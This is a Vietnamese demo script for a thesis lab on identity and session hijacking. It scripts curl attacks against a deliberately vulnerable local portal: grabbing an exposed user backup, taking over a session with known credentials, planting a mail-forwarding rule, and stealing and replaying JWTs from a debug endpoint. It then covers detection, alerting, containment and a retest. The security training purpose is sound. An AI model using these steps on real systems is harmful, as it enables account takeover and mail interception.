# KỊCH BẢN DEMO CHƯƠNG 3 — IDENTITY & SESSION HIJACKING

> Demo live trong tmux: lệnh tấn công ở mục 3 và 7 chạy trực tiếp trong pane; lệnh monitor chạy từ pane MONITOR (host) bằng `docker exec`. Không dùng dấu `\` xuống dòng.

## 0. Biến môi trường

```bash
LAB=web-attk-identity-session-hijacking
LT=~/DATN/labtainer/trunk/scripts/labtainer-student
SRC=~/DATN/DATN-export/web-attk-identity-session-hijacking
PORTAL=$LAB.victim-portal.student
ATTACKER=$LAB.attacker.student
VICTIM=$LAB.victim.student
MONITOR=$LAB.monitor.student
BASE=http://172.26.0.2:8000
LAB_PASS='Us3r01_DATN!2026'
NEW_PASS='N3w_Us3r01!2026'
```

Telegram để trong biến môi trường, không đưa token vào slide/ảnh:

```bash
export TELEGRAM_BOT_TOKEN='<bot token>'
export TELEGRAM_CHAT_ID='<chat id>'
```

## 1. RESET VÀ CHUẨN BỊ MÔI TRƯỜNG

### Cách chính: dùng script chuẩn bị

**Nếu lab chưa start:**

```bash
~/DATN/prepare_ch3_demo.sh --start
```

**Nếu lab đã start:**

```bash
~/DATN/prepare_ch3_demo.sh
```

Script tự làm toàn bộ:
- export `LABTAINER_DIR` và `LABTAINER_DNS`;
- dọn network `lab_net` cũ khi dùng `--start`;
- copy `app.py` mới;
- xóa DB và audit log cũ;
- restart Portal;
- xóa token cũ và reset baseline victim;
- copy `detect.py` / `responder.py`;
- xóa incident/response cũ;
- in baseline sạch và lệnh B1.

Khi thấy:

```text
READY. Start with B1:
```

thì chạy lệnh B1 ngay.

> Không chạy lại script sau khi đã bắt đầu tấn công: script sẽ xóa DB/log và reset lab.

### Ghi chú kỹ thuật

Script đã xử lý hai lỗi thường gặp:

```bash
export LABTAINER_DIR=/home/thanhtam/DATN/labtainer/trunk
export LABTAINER_DNS=10.0.11.20
```

- Thiếu `LABTAINER_DIR` → `LABTAINER_DIR not defined`.
- Thiếu `LABTAINER_DNS` → Docker nhận nhầm `--dns "Servers:"`, không tạo được container.

## 2. SHOW THIẾT LẬP MÔI TRƯỜNG

### Mở terminal trong các container

Chạy trên host:

```bash
~/DATN/open_ch3_terminals.sh
```

Script mở **một cửa sổ tmux chia 4 pane** hiển thị cùng lúc:

```text
ATTACKER .3 | PORTAL .2
------------+-----------
VICTIM .4   | MONITOR .5 (host)
```

Điều khiển:

```text
Ctrl-b ←/→/↑/↓  # chuyển pane
Ctrl-b o        # pane kế tiếp
Ctrl-b z        # phóng to/thu nhỏ pane đang chọn
Ctrl-b d        # detach
```

Chạy lệnh trực tiếp trong từng pane:

- attacker: `BASE=http://172.26.0.2:8000`
- portal: `tail -f /var/log/datn/app.jsonl`
- victim: `./change_password_baseline.sh`
- monitor (host console): dùng `mon`, ví dụ `mon python3 /home/ubuntu/detector/detect.py`

Telegram khi chạy monitor:

```bash
mon python3 /home/ubuntu/detector/detect.py --notify
```


```bash
docker ps --format 'table {{.Names}}\t{{.Status}}'
docker exec "$ATTACKER" hostname -I
docker exec "$PORTAL" hostname -I
docker exec "$VICTIM" hostname -I
docker exec "$MONITOR" hostname -I

docker exec "$ATTACKER" curl -s "$BASE/health"

docker exec "$PORTAL" jq -r \
  'select(.event_type=="login_success" or .event_type=="token_issued")
   | "\(.event_type) src=\(.src_ip) jti=\(.jti)"' \
  /var/log/datn/app.jsonl | tail -2
```

Có thể show thêm:

```bash
docker exec "$MONITOR" python3 /home/ubuntu/detector/detect.py --diff
```

## 3. TẤN CÔNG B1–B5 (LIVE TRONG PANE)

> Mỗi mục chạy trong pane đã ghi. Không dùng `\` xuống dòng; mỗi dòng là một lệnh hoàn chỉnh.

### B1 — Credential Compromise (ATTACKER)

```bash
BASE=http://172.26.0.2:8000
curl -s -o /dev/null -w 'backup: HTTP %{http_code}\n' "$BASE/backup/users.csv"
```

Kết quả: `backup: HTTP 200`.

### B2 — Account Hijacking (ATTACKER)

Chạy lệnh chiếm session (không dùng UI). Dùng jar trong home, không dùng `/tmp/live.jar` vì file cũ có thể bị root sở hữu:

```bash
BASE=http://172.26.0.2:8000
rm -f /home/ubuntu/live.jar
curl -s -o /dev/null -w 'login: HTTP %{http_code}\n' -c /home/ubuntu/live.jar -X POST "$BASE/login" --data-urlencode 'username=user01@datn.local' --data-urlencode 'password=Us3r01_DATN!2026'
curl -s -o /dev/null -w 'profile: HTTP %{http_code}\n' -b /home/ubuntu/live.jar -c /home/ubuntu/live.jar -X POST "$BASE/profile" --data-urlencode 'phone=+84-900-000-000'
curl -s -o /dev/null -w 'profile GET: HTTP %{http_code}\n' -b /home/ubuntu/live.jar "$BASE/profile"
```

Kết quả mong đợi:

```text
login: HTTP 303
profile: HTTP 303
profile GET: HTTP 200
```

Nếu `profile GET: HTTP 303` thì session trong jar không hợp lệ; chạy lại B2 từ dòng `rm -f /home/ubuntu/live.jar`, không dùng jar cũ.

`/home/ubuntu/live.jar` là session user01 bị attacker chiếm.

### B3 — Email Hijacking (ATTACKER)

```bash
BASE=http://172.26.0.2:8000
curl -s -o /dev/null -w 'forward rule: HTTP %{http_code}\n' -b /home/ubuntu/live.jar -c /home/ubuntu/live.jar -X POST "$BASE/mail/forward" --data-urlencode 'target=attacker@datn.local'
curl -s -o /dev/null -w 'send mail: HTTP %{http_code}\n' -b /home/ubuntu/live.jar -c /home/ubuntu/live.jar -X POST "$BASE/mail/send" --data-urlencode 'to=user01@datn.local' --data-urlencode 'subject=Forward test' --data-urlencode 'body=forwarded body'
```

Kết quả mong đợi:

```text
forward rule: HTTP 303
send mail: HTTP 200
```

Nếu `send mail: HTTP 303`, đó là redirect về `/login`, không phải thành công: session B2 đã mất. Chạy lại B2 sạch rồi làm lại B3.

B3 có `mailbox_rule_updated` vì rule cũ `user01.archive` tồn tại — đúng kịch bản.

### B4 — Token Hijacking (ATTACKER)

```bash
BASE=http://172.26.0.2:8000
curl -s "$BASE/debug/sessions" -o /home/ubuntu/live_sessions.json
JWT=$(jq -r '.sessions[] | select(.type=="jwt" and .user_id=="user01@datn.local") | .token' /home/ubuntu/live_sessions.json | head -1)
JTI=$(jq -r '.sessions[] | select(.type=="jwt" and .user_id=="user01@datn.local") | .jti' /home/ubuntu/live_sessions.json | head -1)
echo "stolen token jti: $JTI"
echo "$JWT" > /home/ubuntu/live_victim.jwt
curl -s -o /dev/null -w 'api/me: HTTP %{http_code}\n' -H "Authorization: Bearer $JWT" "$BASE/api/me"
curl -s -o /dev/null -w 'api/mailbox: HTTP %{http_code}\n' -H "Authorization: Bearer $JWT" "$BASE/api/mailbox/summary"
```

Kết quả: `api/me: HTTP 200`, `api/mailbox: HTTP 200`.

### B5 — Session Persistence baseline (VICTIM → ATTACKER)

Pane **VICTIM**:

```bash
cd /home/ubuntu && ./change_password_baseline.sh
```

Kết quả: `password change 200`.

Pane **ATTACKER** — replay token cũ:

```bash
JWT=$(cat /home/ubuntu/live_victim.jwt)
curl -s -o /dev/null -w 'old token replay: HTTP %{http_code}\n' -H "Authorization: Bearer $JWT" http://172.26.0.2:8000/api/me
```

Kết quả baseline: `old token replay: HTTP 200`.

## 4. PHÁT HIỆN VÀ TELEGRAM ALERT (MONITOR host)

### B6a — Phát hiện, chưa gửi Telegram

```bash
cd /home/thanhtam/DATN
docker exec web-attk-identity-session-hijacking.monitor.student python3 /home/ubuntu/detector/detect.py
```

Kỳ vọng:

```text
1 incident CRITICAL / risk 100
5 alert
```

Bước này chỉ ghi incident, **không gửi Telegram**.

Xem nhanh incident:

```bash
docker exec web-attk-identity-session-hijacking.monitor.student python3 -c "import json; d=json.load(open('/home/ubuntu/incident/incident_summary.json')); i=d['incidents'][0]; print(i['incident_id'], i['severity'], i['risk_score'], [s['type'] for s in i['signals']])"
```

### B6b — Gửi 5 alert Telegram

```bash
cd /home/thanhtam/DATN
set -a; . ./.env.telegram; set +a
docker exec -e TELEGRAM_BOT_TOKEN -e TELEGRAM_CHAT_ID web-attk-identity-session-hijacking.monitor.student python3 /home/ubuntu/detector/detect.py --notify
```

Kỳ vọng cuối output:

```text
telegram: 5/5 alert messages sent
```

Telegram nhận 5 tin `[DATN][ALERT]`.

## 5. ĐIỀU TRA / FORENSIC

```bash
mon sha256sum /home/ubuntu/incident/timeline.csv /home/ubuntu/incident/alerts.log /home/ubuntu/incident/incident_summary.json
mon head -n 12 /home/ubuntu/incident/timeline.csv
```

Pane **PORTAL**:

```bash
sha256sum /var/log/datn/app.jsonl
```

## 6. NGĂN CHẶN + TELEGRAM ACTION (MONITOR host)

```bash
cd /home/thanhtam/DATN
set -a; . ./.env.telegram; set +a
docker exec -e TELEGRAM_BOT_TOKEN -e TELEGRAM_CHAT_ID web-attk-identity-session-hijacking.monitor.student python3 /home/ubuntu/responder/responder.py --latest
```

Kỳ vọng:
- Telegram nhận 4 tin `[CONTAIN]` + 1 tin `[SUMMARY]`.
- Các action: revoke sessions, revoke token, blacklist IP `172.26.0.3`, xóa rule `attacker@datn.local`.
- Số session bị revoke có thể nhiều hơn 2 nếu lab có thêm session từ lần đăng nhập trước.

Xem response report:

```bash
docker exec web-attk-identity-session-hijacking.monitor.student cat /home/ubuntu/incident/response_report.json
```

## 7. TẤN CÔNG LẠI — RETEST A

Không reset lab giữa ngăn chặn và retest.

Pane **ATTACKER**:

```bash
BASE=http://172.26.0.2:8000
curl -s -o /dev/null -w 'login .3: HTTP %{http_code}\n' -X POST "$BASE/login" --data-urlencode 'username=user01@datn.local' --data-urlencode 'password=N3w_Us3r01!2026'
JWT=$(cat /home/ubuntu/live_victim.jwt)
curl -s -o /dev/null -w 'old JWT: HTTP %{http_code}\n' -H "Authorization: Bearer $JWT" "$BASE/api/me"
curl -s -o /dev/null -w 'old cookie /profile: HTTP %{http_code}\n' -b /home/ubuntu/live.jar "$BASE/profile"
curl -s -o /dev/null -w 'recreate rule: HTTP %{http_code}\n' -b /home/ubuntu/live.jar -X POST "$BASE/mail/forward" --data-urlencode 'target=attacker2@datn.local'
```

Pane **VICTIM**:

```bash
BASE=http://172.26.0.2:8000
rm -f /home/ubuntu/victim_retest.jar
curl -s -o /dev/null -w 'victim login: HTTP %{http_code}\n' -c /home/ubuntu/victim_retest.jar -X POST "$BASE/login" --data-urlencode 'username=user01@datn.local' --data-urlencode 'password=N3w_Us3r01!2026'
curl -s -o /dev/null -w 'victim send: HTTP %{http_code}\n' -b /home/ubuntu/victim_retest.jar -X POST "$BASE/mail/send" --data-urlencode 'to=user01@datn.local' --data-urlencode 'subject=Retest A demo' --data-urlencode 'body=no forward expected'
```

Pane **PORTAL**:

```bash
sqlite3 /home/ubuntu/webapp/datn.db "SELECT user_id,target_address FROM forwarding_rules; SELECT owner,subject,forwarded FROM mails WHERE subject='Retest A demo';"
```

Kỳ vọng:
- attacker login: `403`
- old JWT: `403`
- old cookie `/profile`: `403`
- recreate rule: `403`
- victim login: `303`
- victim send: `200`
- DB chỉ còn rule admin; mail `forwarded=0`.

## 8. OPTIONAL — B5b HARDENED

Chỉ chạy nếu còn thời gian, sau khi đã chụp xong retest A.

```bash
~/DATN/prepare_ch3_demo.sh --start
```

Sau đó chạy lại B1–B4, rồi:

Pane **VICTIM**:

```bash
cd /home/ubuntu && ./change_password_baseline.sh hardened
```

Pane **ATTACKER**:

```bash
JWT=$(cat /home/ubuntu/live_victim.jwt)
curl -s -o /dev/null -w 'old token after hardened: HTTP %{http_code}\n' -H "Authorization: Bearer $JWT" http://172.26.0.2:8000/api/me
```

Kỳ vọng: `HTTP 401`.

## 9. DỌN LAB

```bash
cd "$LT" && stoplab "$LAB"
```

## 10. CHECKLIST ẢNH CẦN CHỤP

- [ ] EV01 — 4 container/IP/health
- [ ] EV02 — baseline login/token
- [ ] EV03 — Telegram alert (chèn ảnh điện thoại)
- [ ] B1 — backup 200
- [ ] B2 — login/profile 303
- [ ] B3 — rule/mail forward
- [ ] B4 — token/API 200
- [ ] B5a — baseline token 200
- [ ] B5b — hardened token 401
- [ ] EV10 — hash/timeline
- [ ] EV11 — incident/timeline
- [ ] EV12 — detection 1 Critical/5 alert
- [ ] EV13 — S0–S5
- [ ] EV14 — containment 4/4
- [ ] EV15 — Telegram action (chèn ảnh điện thoại)
- [ ] EV16 — retest A

## 11. LƯU Ý KHI DEMO

1. Không reset lab giữa **ngăn chặn** và **retest A**.
2. `detect.py --notify` phải chạy trước responder để Telegram có 5 alert.
3. Đợi responder chạy xong hẳn; không đóng terminal trước khi có `[SUMMARY]`.
4. Không chiếu token bot/chat_id lên màn hình.
5. B3 sẽ ghi `mailbox_rule_updated` vì rule `user01.archive` có sẵn; đây là hành vi đúng.
